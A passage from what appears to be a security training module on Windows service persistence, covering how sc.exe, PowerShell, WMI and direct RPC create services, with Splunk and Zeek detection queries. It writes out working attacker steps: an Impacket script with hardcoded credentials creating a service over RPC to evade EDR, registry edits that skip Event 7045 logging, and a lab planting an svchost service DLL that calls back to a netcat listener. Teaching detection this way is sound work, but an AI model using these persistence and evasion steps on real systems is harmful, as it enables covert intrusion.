| table _time, src_ip, dest_ip, endpoint, named_pipe, operation
```

![Splunk ‘New Search’ showing one Zeek DCE/RPC event: 10.0.10.100 to 10.0.10.20 accessing named pipe \\PIPE\\atsvc (endpoint sasec, operation SASSetAccountInformation).](images/module-339-097.png)

## Scheduled Task SMB write

This search aims to detect all instances of SMB file activity within the remote folders `Windows\Tasks` and `Windows\system32\Tasks`.

```spl
index=zeek sourcetype=bro_smb_files name IN ("*Windows\\\\Tasks*","*Windows\\\\system32\\\\Tasks*")
| table _time, src_ip, dest_ip, dest_port, name, path
```

![Splunk search results for Zeek SMB file events in Windows\\Tasks: two entries showing 10.0.10.100 accessing \\\\dc01\\c\$ on 10.0.10.20:445, including Windows\\Tasks\\Schtasks run notepad.job.](images/module-339-098.png)


# Windows Service Creation Internals

## Introduction to Windows Services

Adversaries may create or modify Windows services to establish persistence by ensuring that malicious payloads execute automatically on a compromised system. During system startup, Windows launches services that run in the background to support core operating system functions. Configuration details for these services, such as the executable path and recovery commands, are stored within the Windows Registry.

Attackers can exploit this mechanism by installing a new service or altering an existing one so that their payload executes whenever the system starts. Service configurations can be created or modified using:
- Built-in system utilities such as sc.exe or New-Service
- Through Windows API calls
- By directly editing the relevant Registry keys.

In some cases, adversaries deploy malicious or vulnerable drivers using the Windows service framework. After placing a driver file (for example, a .sys file) on disk, it can be loaded by registering it as a service. This may be accomplished through API functions such as [CreateServiceW](https://learn.microsoft.com/en-us/windows/win32/api/winsvc/nf-winsvc-createservicew), lower-level Native API functions such as [ZwLoadDriver](https://learn.microsoft.com/en-us/windows-hardware/drivers/ddi/wdm/nf-wdm-zwloaddriver) and [ZwSetValueKey](https://learn.microsoft.com/en-us/windows-hardware/drivers/ddi/wdm/nf-wdm-zwsetvaluekey), manual Registry modifications, or command-line tools such as `PnPUtil.exe`.

These drivers may then be used as rootkits to conceal malicious activity from security tools. Attackers may also leverage the `Bring Your Own Vulnerable Driver` (BYOVD) technique, where a legitimately signed but vulnerable driver is loaded onto the system to enable privilege escalation or bypass security controls.

Because services can be created by administrators but run under SYSTEM-level privileges, they provide adversaries with a powerful method for privilege escalation and persistence. To evade detection, malicious services often attempt to blend in with legitimate components by using deceptive names that resemble trusted operating system services or commonly used software.


## Sc.exe create

A subkey and corresponding entries for a service are created in both the registry and the Service Control Manager database using [sc.exe create](https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/sc-create).

![Diagram showing help menu for service creation command sc create](images/module-339-099.png)

To create a service, we will use the following command, which should automatically run `BeaconService` after system boot.

```shell
C:\> sc.exe create BeaconService binpath=C:\Payload\BeaconService.exe start=auto
```


To create a service, `sc.exe` opens a handle to the Service Control Manager (SCM) using the Windows API function [OpenSCManagerW](https://learn.microsoft.com/en-us/windows/win32/api/winsvc/nf-winsvc-openscmanagerw). While `OpenSCManagerW` is exported in `Advapi32.dll`, calls to this function are forwarded to another library, `Sechost.dll`. `Sechost.dll` is the host library for Service Control Manager client API calls. This can be identified through both Process Monitor call stack analysis and reversing `sc.exe`.

Process Monitor call stack analysis for `sc.exe` `RegOpenKey` event `HKLM\Software\Microsoft\Rpc` event:

![Diagram showing procmon process stack](images/module-339-102.png)

`sc.exe` analysis with IDA:


![Decompiled code handling a ‘create’ command: opens the Service Control Manager (OpenSCManagerW) and calls DoCreateService to create a Windows service, with error handling (CreateUsage).](images/module-339-101.png)

If we dive into `sechost.dll`'s implementation of `OpenSCManagerW`, we will discover that it simply uses `NdrClientCall2` to make an RPC call.

![Decompiled code that tries to bind to the Service Control Manager over RPC (named pipe or TCP), calls NdrClientCall2, then falls back to OpenSCManagerLegacy if needed.](images/module-339-100.png)

The first argument `pStubDescriptor_1800660A0` is a pointer to the MIDL-generated [MIDL_STUB_DESC](https://learn.microsoft.com/en-us/windows/win32/api/rpcndr/ns-rpcndr-midl_stub_desc) structure, which contains information about the description of the remote interface.


```cpp
typedef struct _MIDL_STUB_DESC {
  void                                 *RpcInterfaceInformation;
  void * )(size_t)                                 *(pfnAllocate;
  void()(void *)                                * pfnFree;
  union {
    handle_t              *pAutoHandle;
    handle_t              *pPrimitiveHandle;
    PGENERIC_BINDING_INFO pGenericBindingInfo;
  } IMPLICIT_HANDLE_INFO;
  const NDR_RUNDOWN                    *apfnNdrRundownRoutines;
  const GENERIC_BINDING_ROUTINE_PAIR   *aGenericBindingRoutinePairs;
  const EXPR_EVAL                      *apfnExprEval;
  const XMIT_ROUTINE_QUINTUPLE         *aXmitQuintuple;
  const unsigned char                  *pFormatTypes;
  int                                  fCheckBounds;
  unsigned long                        Version;
  MALLOC_FREE_STRUCT                   *pMallocFreeStruct;
  long                                 MIDLVersion;
  const COMM_FAULT_OFFSETS             *CommFaultOffsets;
  const USER_MARSHAL_ROUTINE_QUADRUPLE *aUserMarshalQuadruple;
  const NDR_NOTIFY_ROUTINE             *NotifyRoutineTable;
  ULONG_PTR                            mFlags;
  const NDR_CS_ROUTINES                *CsRoutineTables;
  void                                 *ProxyServerInfo;
  const NDR_EXPR_DESC                  *pExprInfo;
} MIDL_STUB_DESC;
```

`RpcInterfaceInformation` is stored in the `RPC_SERVER_INTERFACE` structure, where we can find a remote interface GUID. In our case, it corresponds to `367ABB81-9844-35F1-AD32-98F038001003`, which is a well-known RPC endpoint: `\PIPE\svcctl`.

![Disassembler view showing an .rdata RPC interface structure with GUID fields, versions, and dispatch table pointers.](images/module-339-104.png)

The second argument to `NdrClientCall2` points to the MIDL-generated procedure format string that describes the method and its parameters. This structure can be converted into `NDR_DCOM_OI2_PROC_HEADER`, where the procedure number will be the fifth element, in our case, it is `0x40`, or `64`.

![Disassembler screenshot showing a data structure labeled NDR_DCOM_OI2_PROC_HEADER with its fields displayed in a struct view.](images/module-339-103.png)

Procedure number `64` corresponds to the [ROpenSCManager2](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-scmr/41aef5ef-1694-4c42-95f4-ae3b0e0643ed) method.

To find the RPC server implementation, we can utilize the PowerShell function `Get-RpcServer` (part of the `NtObjectManager` PowerShell module). We can pass the path to the DLL or EXE file to extract the embedded RPC servers. If we don’t know exactly where the RPC server is implemented, we could try to enumerate all EXEs and DLLs inside the `system32` folder. 

Based on `Get-RpcServer`'s output, the RPC server corresponds to `services.exe`.

```powershell
PS C:\> ls C:\Windows\System32\* | Get-RpcServer | Select-RpcServer -InterfaceId "367ABB81-9844-35F1-AD32-98F038001003"
```
![Windows PowerShell showing Get-RpcServer filtered by InterfaceId 367ABB81-9844-35F1-AD32-98F038001003; output lists services.exe (ver 2.0, 67 procs, 1 endpoint), Running: False.](images/module-339-111.png)

Once `sc.exe` obtains a handle to the Service Control Manager, it will use the `CreateServiceW` API call to create a service object and add it to the Service Control Manager database.

![Decompiled code calling CreateServiceW to create a Windows service, then checking success and handling errors via GetLastError](images/module-339-110.png)

`CreateServiceW` is implemented in `sechost.dll` in the same way as `OpenSCManagerW`. It is a wrapper around an RPC call to `svcctl` endpoint interface and uses procedure number `60` (`0x3c`), which corresponds to `RCreateWowService`.

![Decompiled code calling NdrClientCall2 (RPC) with Service Control Manager parameters (service name, access, service type/start type, binary path) to create/configure a Windows service.](images/module-339-109.png)

Analyzing the `services.exe` `RCreateWowService` method, we end up in `ScCreateService`, where the main logic is implemented. Without going into much detail, `ScCreateService` creates multiple registry keys under the `HKLM\System\CurrentControlSet\Services` registry path. The `Services` key is a nonvolatile representation of the Service Control Manager database.

![Process Monitor showing services.exe (PID 620) reading C:\Windows\System32\services.exe and setting registry values under HKLM\System\CurrentControlSet\Services\BeaconService (highlighted).](images/module-339-108.png)

Let’s now take a look at how services are loaded after a machine reboots. When the services.exe process starts, it initializes the SCM database with the `ScInitDatabase` function. `ScInitDatabase` enumerates all services in the registry path `System\CurrentControlSet\Services`, along with their settings, to create an internal database.

![Process Monitor showing services.exe (PID 620) querying registry keys under HKLM\System\CurrentControlSet\Services, including BeaconService (highlighted).](images/module-339-107.png)

After the SCM database is initialized, the function `ScAutoStartServices` is invoked to start all services. In old versions of Windows, it was also possible to use `RunServices` and `RunServicesOnce` registry keys to automatically start the service.


![Process Monitor showing services.exe (PID 620) creating and starting C:\Payload\BeaconService.exe, with related registry activity under HKLM\System\CurrentControlSet\Services\BeaconService.](images/module-339-106.png)

## Summary

1. Sc.exe loads sechost.dll to make RPC requests to Services.exe.
2. When Services.exe receives the RCreateWowService RPC request, it will create service-related registry keys under HKLM\System\CurrentControlSet\Services.
3. When Services.exe starts, it will initialize the SCM database from the registry and launch all services whose Start registry value corresponds to autostart.

![Diagram: sc.exe (via sechost.dll) uses RPC to services.exe to create a service, which writes HKLM\System\CurrentControlSet\Services\BeaconService keys (Type, Start, ErrorControl, ImagePath, ObjectName) and spawns BeaconService.exe.](images/module-339-105.png)

## Practical Task


<div class="card bg-light">
    <div class="card-body">
				 <p class="mb-0"><strong>Note: </strong>To perform the tasks in the target (VM), let's navigate to the bottom of this section and click on "<code>Click here to spawn the target system!</code>". Then, let's RDP into the Target IP for <code>ACADEMY-PTCA-PC01</code> using the provided credentials.
</p>
    </div>
</div>


Start monitoring with tools such as Procmon, and also keep an eye on the event logs.

1. Create a service using `sc.exe`, which should automatically run `BeaconService.exe` after system boot. 

```shell
C:\> sc.exe create BeaconService binpath=C:\Payload\BeaconService.exe start=auto
```

2. Start the service. 

```shell
C:\> sc.exe start BeaconService
```

3. Check the status.

```shell
C:\> sc query BeaconService
```

Analyze the events in Procmon as shown in the section.


# Service Creation using PowerShell, WMI, RPC, and Registry

## New-Service

PowerShell cmdlet that creates a new Windows service. [New-Service](https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.management/new-service?view=powershell-7.5) is part of the `Microsoft.PowerShell.Management` module.

```powershell
New-Service
    [-Name] <String>
    [-BinaryPathName] <String>
    [-DisplayName <String>]
    [-Description <String>]
    [-SecurityDescriptorSddl <String>]
    [-StartupType <ServiceStartupType>]
    [-Credential <PSCredential>]
    [-DependsOn <String[]>]
    [-WhatIf]
    [-Confirm]
    [<CommonParameters>]
```

If we look into the `Microsoft.PowerShell.Management` manifest, we will discover that `Microsoft.PowerShell.Commands.Management.dll` contains the implementation for the `New-Service` cmdlet. Many PowerShell cmdlets are implemented as C# classes.

![Screenshot of PowerShell module manifest text with the line NestedModules="Microsoft.PowerShell.Commands.Management.dll" highlighted.](images/module-339-115.png)

The `New-Service` cmdlet is implemented as the `NewServiceCommand` class. To create a service, it uses the same Windows API calls, `OpenSCManager` and `CreateServiceW`, but to be able to execute them, Platform Invocation Services is used. Platform Invocation Services (PInvoke) is a mechanism in .NET that allows managed code (C#) to call unmanaged functions residing in native (unmanaged) DLLs.

![Screenshot of C# code creating a Windows service via CreateServiceW, handling GetLastWin32Error and a permission-denied error.](images/module-339-114.png)

To be able to call an unmanaged function, it should first be declared.

![Screenshot of C# P/Invoke declarations for advapi32.dll CreateServiceW and kernel32.dll CreateJobObject, with token/RID comments above.](images/module-339-113.png)

From this point, the call to `CreateServiceW` from `advapi32.dll` will be proxied to `sechost.dll`, and an RPC request will be made to `services.exe`, which will create the necessary registry keys in the same way as with `sc.exe`.

![Sysinternals Process Monitor showing services.exe accessing HKLM\System\CurrentControlSet\Services\PowerShellBeaconService registry keys (highlighted).](images/module-339-112.png)

## Win32_Service create

The `Win32_Service` WMI (Windows Management Instrumentation) class in Windows provides a representation of a service on a Windows system. It allows interaction with existing services and the creation of new services through WMI methods. To create a new service, we can utilize the `Create` method with the `Invoke-CimMethod` cmdlet, which invokes a method of a CIM class or CIM instance using the name-value pairs specified by the `Arguments` parameter.

```powershell
Invoke-CimMethod -ClassName Win32_Service -Namespace Root/CIMV2 -MethodName Create -Arguments @{
    Name='WMIService'; 
    DisplayName='WMIService';PathName  = 'C:\Payload\BeaconService.exe';
    ServiceType=[byte]16;ErrorControl = [byte]2; StartMode = 'Automatic'; 
    DesktopInteract = $True; StartName = '.\LocalSystem'; StartPassword = ''
}
```

`Win32_Service` is implemented in `CIMWin32.dll` and defined in `CIMWin32.mof`, which are located in the `C:\Windows\system32\wbem` folder. To execute service related methods, `CIMWin32.dll` uses `Win32_BaseService::ExecMethod`.

![Decompiled code comparing a command string to service actions (Start, Stop, Pause, Resume, Create, Change, Delete) and calling corresponding Win32_BaseService::Exec* functions.](images/module-339-118.png)

If we dive into the `Win32_BaseService::ExecCreate` implementation, we will discover that, to create a service, it uses the same pair of WINAPI calls: `OpenSCManagerW` and `CreateServiceW`.

![Decompiled code opening the Service Control Manager (OpenSCManagerW) and creating a Windows service via CreateServiceW, setting service name, start name, password, and load-order group.](images/module-339-117.png)

In this case, the `wmiprvse.exe` process loads `cimwin32.dll` and `sechost.dll` to make RPC requests to `services.exe` to create a service.

![Sysinternals Process Monitor showing activity reading cimwin32.dll and registry access to HKLM\System\CurrentControlSet\Services\WMIService (highlighted).](images/module-339-116.png)

## Direct hRCreateServiceW RPC call and direct registry modification

Most of the approaches to create a service we have reviewed so far rely on using `sechost.dll`'s `OpenSCManagerW` and `CreateServiceW` calls to craft RPC requests to the SCM, but it is possible to manually craft RPC requests to create a service. [Impacket](https://github.com/fortra/impacket) is a collection of Python classes for working with network protocols and is focused on providing low-level programmatic access to packets and, for some protocols (e.g., SMB1-3 and MSRPC), the protocol implementation itself. An alternative is to use the `NtObjectManager` PowerShell module.

Following the Python code, it connects to the `svcctl` interface and makes the `hROpenSCManagerW` and `hRCreateServiceW` RPC calls to create a service.

```python
	remoteName="127.0.0.1"
	stringbinding = r'ncacn_np:%s[\pipe\svcctl]' % remoteName
	rpctransport = transport.DCERPCTransportFactory(stringbinding)
	rpctransport.set_dport(445)
	rpctransport.setRemoteHost(remoteName)
	rpctransport.set_credentials("Administrator", "Passw0rd!", "CORP", "", "", "")
	dce = rpctransport.get_dce_rpc()
	dce.connect()
	dce.bind(scmr.MSRPC_UUID_SCMR)
	rpc = dce
	ans = scmr.hROpenSCManagerW(rpc)
	scManagerHandle = ans['lpScHandle']
	scmr.hRCreateServiceW(rpc, scManagerHandle, "DirectRPCService" + '\x00', "DirectRPCService" + '\x00', lpBinaryPathName="C:\Payload\BeaconService.exe" + '\x00')
```

A direct RPC call is a stealthier method for creating a service because it bypasses the `CreateServiceW` WINAPI call, which may potentially be monitored by EDR solutions.

![Sysinternals Process Monitor showing python.exe TCP send/receive to DC01.corp.local on microsoft-ds, and services.exe creating registry keys under HKLM\System\CurrentControlSet\Services\DirectRPCService.](images/module-339-123.png)

A stealthier way to create a service is to directly modify the registry by creating service-related keys. When the services.exe process starts, it initializes the SCM database from the registry `HKLM\System\CurrentControlSet\Services`, so if we manually create the necessary service registry keys, such a service will be loaded and launched by `services.exe`.

![Sysinternals Process Monitor showing reg.exe repeatedly creating and updating HKLM\System\CurrentControlSet\Services\RegistryService registry keys and values.](images/module-339-122.png)

When a service is created with the `hRCreateServiceW` RPC call, it leads to the execution of the `ScCreateService` function in `services.exe`. After `ScCreateService` creates `ServiceRecord` (the service representation in the registry), it calls the `ScLogServiceInstallEvent` function, which leads to the `EvtIntReportEventAndSourceAsync` WINAPI call.

![Decompiled code showing Service Control Manager logging a service install event, with a WPP trace GUID constant highlighted.](images/module-339-121.png)

`EvtIntReportEventAndSourceAsync` is responsible for generating Security Event 7045. So, if a service was created through direct registry modification, there won’t be a corresponding service creation event log.

![Windows Event Viewer “Service Control Manager” Event 7045 showing a service installed: BeaconService (C:\Payload\BeaconService.exe), auto start, runs as LocalSystem.](images/module-339-120.png)



## Practical Tasks


<div class="card bg-light">
    <div class="card-body">
				 <p class="mb-0"><strong>Note: </strong>To perform the tasks in the target (VM), let's navigate to the bottom of this section and click on "<code>Click here to spawn the target system!</code>". Then, let's RDP into the Target IP for <code>ACADEMY-PTCA-PC01</code> using the provided credentials. Also, login to remote machine <code>ACADEMY-PTCA-DC01</code> to check for task creation, traffic capture, and event logs.
</p>
    </div>
</div>


### Task 1. Run the service through RPC 

Execute the file `rpc-service.exe` from the following path:  

`C:\Users\Administrator\Desktop\practical\service\`

This will create a service directly through RPC. 

![Administrator Command Prompt running rpc-service.exe, showing connection to RPC/SCMR, service creation steps, and “Service created successfully” (highlighted).](images/module-339-119.png)

Investigate the activity that has occurred and answer the questions based on your analysis.

### Task 2. Create a service using PowerShell. 

Go to the following location:

`C:\Users\Administrator\Desktop\practical\service`

Install the service using the following command in PowerShell:

```powershell
PS C:\Users\Administrator\Desktop\practical\service> . .\ps-service.ps1
PS C:\Users\Administrator\Desktop\practical\service> Install-WinService
```

Start the newly created service, and take a look through its parameters, description, name, etc.


# Standalone and Shared Services

Windows native services are split into two categories: those `operating in their own process` and those `sharing a process with other services`. We have already covered standalone services, i.e., those operating in their own process. In this section, we'll discuss the shared services. 

For example, the LSASS process hosts multiple security-related services such as the Security Accounts Manager (SamSs), Net Logon (Netlogon), Encrypting File System (EFS), and Crypto Next Generation (CNG) Key Isolation (KeyIso) services.

Windows has a generic process, Service Host (`Svchost.exe`), designed to accommodate multiple services. Multiple instances of SvcHost run as different processes. Such services are implemented as DLLs and are specified in the service registry key via the ImagePath definition of the form `%SystemRoot%\System32\svchost.exe -k netsvcs -p`. The service's registry key must also have the registry value `ServiceDll` under the Parameters subkey, referencing the service DLL. Services sharing the same SvcHost process use the same parameter for a unified entry in the Service Control Manager database. During service startup, when the SCM encounters the first service with a specific SvcHost ImagePath parameter, it creates a new image database entry and initiates an SvcHost process accordingly. The parameter defined with the `-k` switch represents the service group.

## Shared-Service Creation Process

The shared-service creation process involves the following steps:

1. First, a service with type share and a binPath equal to the svchost process is created.
2. Then the ServiceDll value is set to the service DLL file under the service’s Parameters subkey.
3. Finally, the service is added to the related svchost group within the `HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Svchost` registry key.

![Shared service creation process](images/module-339-129.png)

After a system reboot, the service DLL will be loaded as part of the `svchost.exe` process.

![service DLL will be loaded as part of svchost.exe process](images/module-339-128.png)

We can verify it by running the service as well. 

![service DLL will be loaded as part of svchost.exe process](images/module-339-127.png)

While the documentation says that a service must have a registry value named `ServiceDll` under a `Parameters` subkey, in practice, if the `Parameters` subkey is missing, the `ServiceDll` value will be loaded from the service registry itself. Another registry value that may be worth looking for is `ServiceManifest`, which can also be located in the `Parameters` subkey or the service registry key. If `ServiceManifest` is present and valid, `ServiceDll` is ignored, so that the DLL is loaded from the manifest instead.

![DLL is loaded from the manifest instead](images/module-339-126.png)

A malicious shared service can be harder to detect, as service log event 7045 ("A service was installed in the system") will reference a benign `svchost` process as the Service File Name, though such behavior can be used for detection by itself.

![service log event 7045 showing a service was installed in the system](images/module-339-125.png)

## Summary

To summarize the service creation process:

- Native tools use WINAPI calls, `OpenSCManagerW` and `CreateServiceW`, to create a service. Both of these calls are implemented in `sechost.dll`.
- `OpenSCManagerW` and `CreateServiceW` make RPC calls to the services interface `367ABB81-9844-35F1-AD32-98F038001003` to create a service. It is possible to make direct RPC requests to the services interface instead of using the `OpenSCManagerW` and `CreateServiceW` WINAPI calls.
- `Services.exe` creates registry keys and values under the `HKLM\System\CurrentControlSet\Services` registry path. It is possible to manually create service registry keys and bypass service creation logging.
- When the system boots, `Services.exe` initializes the Service Control Manager database from the `HKLM\System\CurrentControlSet\Services` registry and starts all services that have a Start value designating autostart. Depending on the service type, the service will be launched as a standalone process or as part of a shared `svchost` process.

![Summary of Service creation process](images/module-339-124.png)

## Practical Task

<div class="card bg-light">
    <div class="card-body">
				 <p class="mb-0"><strong>Note: </strong>To perform the tasks in the target (VM), let's navigate to the bottom of this section and click on "<code>Click here to spawn the target system!</code>". Then, let's RDP into the Target IP for <code>ACADEMY-PTCA-PC01</code> using the provided credentials. Also, login to remote machine <code>ACADEMY-PTCA-DC01</code> to check for task creation, traffic capture, and event logs.
</p>
    </div>
</div>


Start a netcat listener on `DC01` at port 8080.

```cmd-Session
C:\> nc -lnvp 8080
Ncat: Version 5.59BETA1 ( http://nmap.org/ncat )
Ncat: Listening on 0.0.0.0:8080
```

And we'll create a shared service on `PC01`, which will connect to our netcat on DC01. Let's work on PC01.

1. `Create the Service Entry`: Create a service whose binary path points to `svchost.exe` and mark it as a shared service.

```cmd-Session
C:\> sc create BeaconService binPath= "C:\Windows\System32\svchost.exe -k netsvcs -p" type= share start= auto
[SC] CreateService SUCCESS
```

2. `Configure the Service DLL`: DLL-based services require a `ServiceDll` value under the `Parameters` key.

```cmd-Session
C:\> reg add "HKLM\SYSTEM\CurrentControlSet\Services\BeaconService\Parameters" /v ServiceDll /t REG_EXPAND_SZ /d C:\Payload\beacon.service.dll /f

The operation completed successfully.
```

3. `Add Service to an svchost group`: Svchost groups are defined in `HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Svchost`. First, we'll check existing services:

```cmd-Session
C:\> reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Svchost" /v netsvcs

HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Svchost
    netsvcs    REG_MULTI_SZ    lanmanserver\0gpsvc\0IKEEXT\0AppMgmt\0iphlpsvc\0seclogon\0msiscsi\0EapHost\0schedule\0sacsvr\0winmgmt\0ProfSvc\0SessionEnv\0wercplsupport\0PushToInstall\0InstallService\0shpamsvc\0DmEnrollmentSvc\0Themes\0TokenBroker\0UserManager\0lfsvc\0FastUserSwitchingCompatibility\0Ias\0Irmon\0Nla\0Ntmssvc\0NWCWorkstation\0Nwsapagent\0Rasauto\0Rasman\0Remoteaccess\0SENS\0Sharedaccess\0SRService\0Tapisrv\0Wmi\0WmdmPmSp\0wuauserv\0BITS\0ShellHWDetection\0LogonHours\0PCAudit\0helpsvc\0uploadmgr\0dmwappushservice\0wisvc\0WpnService\0UsoSvc\0NetSetupSvc\0wlidsvc\0DsmSvc\0NcaSvc\0AppInfo\0CertPropSvc\0SCPolicySvc
```

Then, we'll append our service to this list:

```cmd-Session
C:\> reg add "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Svchost" /v netsvcs /t REG_MULTI_SZ /d lanmanserver\0gpsvc\0IKEEXT\0AppMgmt\0iphlpsvc\0seclogon\0msiscsi\0EapHost\0schedule\0sacsvr\0winmgmt\0ProfSvc\0SessionEnv\0wercplsupport\0PushToInstall\0InstallService\0shpamsvc\0DmEnrollmentSvc\0Themes\0TokenBroker\0UserManager\0lfsvc\0FastUserSwitchingCompatibility\0Ias\0Irmon\0Nla\0Ntmssvc\0NWCWorkstation\0Nwsapagent\0Rasauto\0Rasman\0Remoteaccess\0SENS\0Sharedaccess\0SRService\0Tapisrv\0Wmi\0WmdmPmSp\0wuauserv\0BITS\0ShellHWDetection\0LogonHours\0PCAudit\0helpsvc\0uploadmgr\0dmwappushservice\0wisvc\0WpnService\0UsoSvc\0NetSetupSvc\0wlidsvc\0DsmSvc\0NcaSvc\0AppInfo\0CertPropSvc\0SCPolicySvc\0BeaconService
Value netsvcs exists, overwrite(Yes/No)? Yes
The operation completed successfully.
```

`Note`: We must append to the existing list, not overwrite it with a single entry, because it is not just a single service entry; it is a large list of critical Windows services that run inside `svchost.exe`.

4. Start the service, and we should get a connection on the remote machine. Press the `Enter` key to interact with it.

![Connection from PC01](images/module-339-130.png)

Analyze the logs and ProcMon events to get more visibility and answer the questions at the end of this section.


# Detection of Service Persistence

There are multiple detections we can develop to detect service creation and execution based on process, system, and network activities, depending on the stage of the attack.

## Detection of Service Configuration and Creation using sc.exe

This search aims to detect instances where a service may have been created or manipulated using `sc.exe`.

```spl
index=windows source="XmlWinEventLog:Microsoft-Windows-Sysmon/Operational" EventCode=1 process_name=sc.exe AND (process="*create*" OR process="*config*")
| table _time, host, user, process
```

![Splunk search results for Sysmon process creation showing sc.exe run by Administrator on DC01 to create BeaconService (binpath=C:\Windows\system32\BeaconService.exe, start=auto).](images/module-339-131.png)

## Detection of Service Creation via PowerShell Cmdlets

Identify attempts or instances of service creation leveraging PowerShell cmdlets. It covers both `New-Service` and WMI `Invoke-CimMethod` cmdlets usage to create a service.

```spl
index=windows source="WinEventLog:Windows PowerShell" "*New-Service*" OR ("*Invoke-CimMethod*" AND "*Win32_Service*" AND "*Create*")
| rex field=_raw "CommandLine=(?P<cmd>.*)"
| table _time, cmd
```
![Splunk search results showing two PowerShell service-creation commands: Invoke-CimMethod Win32_Service Create and New-Service, both pointing to C:\Windows\system32\BeaconService.exe.](images/module-339-132.png)

## Changes to Services Registry

This Splunk search focuses on Sysmon events (Event Codes 12 and 13) associated with modifications to system services within the Windows Registry path `SYSTEM\CurrentControlSet\services`. This search is very noisy but can be a good starting point for service persistence hunting.

```spl
index=windows source="XmlWinEventLog:Microsoft-Windows-Sysmon/Operational" (EventCode=12 OR EventCode=13) TargetObject="*\\SYSTEM\\CurrentControlSet\\services\\*"
| table _time, host, user, EventDescription, process_path, TargetObject, Details
```
![Splunk search results for Sysmon registry events (Event ID 12/13) showing services.exe on DC01 (user SYSTEM) setting values under HKLM\System\CurrentControlSet\Services\WpnUserService_12df7d (e.g., DisplayName, ImagePath).](images/module-339-133.png)

## Detection of Auto Start Standalone Service Creation

The previous Splunk search can be narrowed down to find only registry creation/modification events related to services that have Start parameter equal to `autostart` and the Type parameter equal to `Own process`. These parameters are usually set during service creation.

```spl
index=windows source="XmlWinEventLog:Microsoft-Windows-Sysmon/Operational" (EventCode=12 OR EventCode=13) TargetObject="*\\SYSTEM\\CurrentControlSet\\services\\*" AND (TargetObject="*\\ImagePath" OR (TargetObject="*\\Type" AND Details="DWORD (0x*10)") OR (TargetObject="*\\Start" AND Details="DWORD (0x00000002)"))
| rex field=TargetObject "HKLM\\\System\\\CurrentControlSet\\\Services\\\(?P<service_name>[^\\\]*)"
| stats min(_time) as _time, values(TargetObject) as TargetObjects, values(Details) as Details by host, user, process_path, service_name
| where match(TargetObjects,"\\Start") AND match(TargetObjects,"\\\Type")
```

![Splunk table of Sysmon registry events on DC01 showing services.exe (user SYSTEM) setting ImagePath, Start, and Type for BeaconService, PowerShellBeaconService, and WMIService to C:\Windows\system32\BeaconService.exe.](images/module-339-134.png)

## Registry Modification of Svchost groups

To run, shared services need to be added to the related `svchost` service group in `HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Svchost`, so it may be worth monitoring any changes to this registry path.

```spl
index=main source="XmlWinEventLog:Microsoft-Windows-Sysmon/Operational" (EventCode=12 OR EventCode=13) TargetObject="*SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Svchost*"
| table _time, user, host, process_name, TargetObject, Details
```

![Splunk results for Sysmon registry event showing reg.exe (Administrator on DC01) modifying HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Svchost\netsvcs with binary data.](images/module-339-136.png)

## Remote Service Network Detection

The remote service creation process is almost the same as with local, except RPC calls will be directed to the remote machine's SVCCTL endpoint using DCE/RPC. First, a remote service manager handle will be retrieved with the `OpenSCManager2` call, and then a `CreateServiceW` call will be made to create a service.

![Wireshark packet list filtered to DCERPC/SVCCTL showing OpenSCManager2 and CreateServiceW requests/responses between 10.0.10.103 and 10.0.10.102 over SMB (port 445).](images/module-339-135.png)

Service-related DCE/RPC calls can be collected with Zeek.

```spl
index="zeek" sourcetype=bro_dce_rpc endpoint=svcctl
| table _time, src_ip, dest_ip, dest_port, endpoint, named_pipe, operation
```

![Splunk table of Zeek DCE/RPC svcctl events showing 10.0.10.103 → 10.0.10.102 over port 445 (\\pipe\\ntsvcs) with operations OpenSCManager2, CreateServiceW, and CloseServiceHandle.](images/module-339-137.png)

For detection we can use the operation filter `CreateServiceW`, which is used to create a service.


```spl
index="zeek" sourcetype=bro_dce_rpc operation="CreateServiceW"
| table _time, src_ip, dest_ip, dest_port, endpoint, named_pipe, operation
```

![Splunk results showing two Zeek DCE/RPC svcctl CreateServiceW events from 10.0.10.103 to 10.0.10.102 over port 445 (\\pipe\\ntsvcs).](images/module-339-139.png)

## Windows Event Logs

By default, Event 7045 (A service was installed in the system) is logged when a new service is created. It provides vital information about service name, image path, start type, and service account. Event 7045 is located in the System log and is usually missed by attackers trying to cover their traces with clearing Security Logs.

![Windows Event Viewer Service Control Manager Event 7045 showing BeaconService installed (C:\Windows\system32\BeaconService.exe), auto start, running as LocalSystem on DC01.corp.local.](images/module-339-138.png)

The following Splunk query can be used to search for “service was installed” system events with the most important fields.

```spl
index=windows source="XmlWinEventLog:System" EventCode=7045
| table _time, Computer, user, ServiceName, ImagePath, ServiceType, StartType
```

![Splunk table for Windows System Event ID 7045 on DC01.corp.local showing services PowerShellBeaconService and BeaconService installed with ImagePath=C:\Windows\system32\BeaconService.exe, user mode service, auto start.](images/module-339-143.png)

## Services RPC calls detection

`Microsoft-Windows-RPC` ETW events can be used to detect calls to the Interface associated with the Service Control Manager Remote Protocol, but RPC event volumes can be significant.

![Windows Event Viewer XML details for Microsoft-Windows-RPC Event ID 5, showing InterfaceUuid {367abb81-9844-35f1-ad32-98f038001003} and Endpoint “ntsvcs”.](images/module-339-142.png)

Another approach we can use is to utilize the Remote Procedure Call filter. Once the Audit RPC Events policy is configured and the audit filter is applied, RPC events will be written to the Security Event Log. To apply RPC filters, we can either use WINAPI or netsh.

Using Netsh:

![Administrator Command Prompt using netsh rpc filter to add a user‑mode permit rule with auditing and a condition matching interface UUID 367abb81-9844-35f1-ad32-98f038001003, then creating the filter (FilterKey shown).](images/module-339-141.png)


![Windows Security Auditing Event 5712 showing an attempted RPC call by services.exe (PID 640) using interface UUID {367abb81-9844-35f1-ad32-98f038001003} and protocol ncacn_np (audit success).](images/module-339-140.png)


# Registry Persistence Techniques

Adversaries can establish persistence on a system by placing a program in the startup folder or referencing it via a Registry run key. When a user logs in, any program added to these "run keys" in the Registry or the startup folder will automatically execute. The execution of these programs occurs under the user's account, inheriting the permission level associated with that account. Run keys may exist under multiple hives.


The following run keys are created by default on Windows systems:

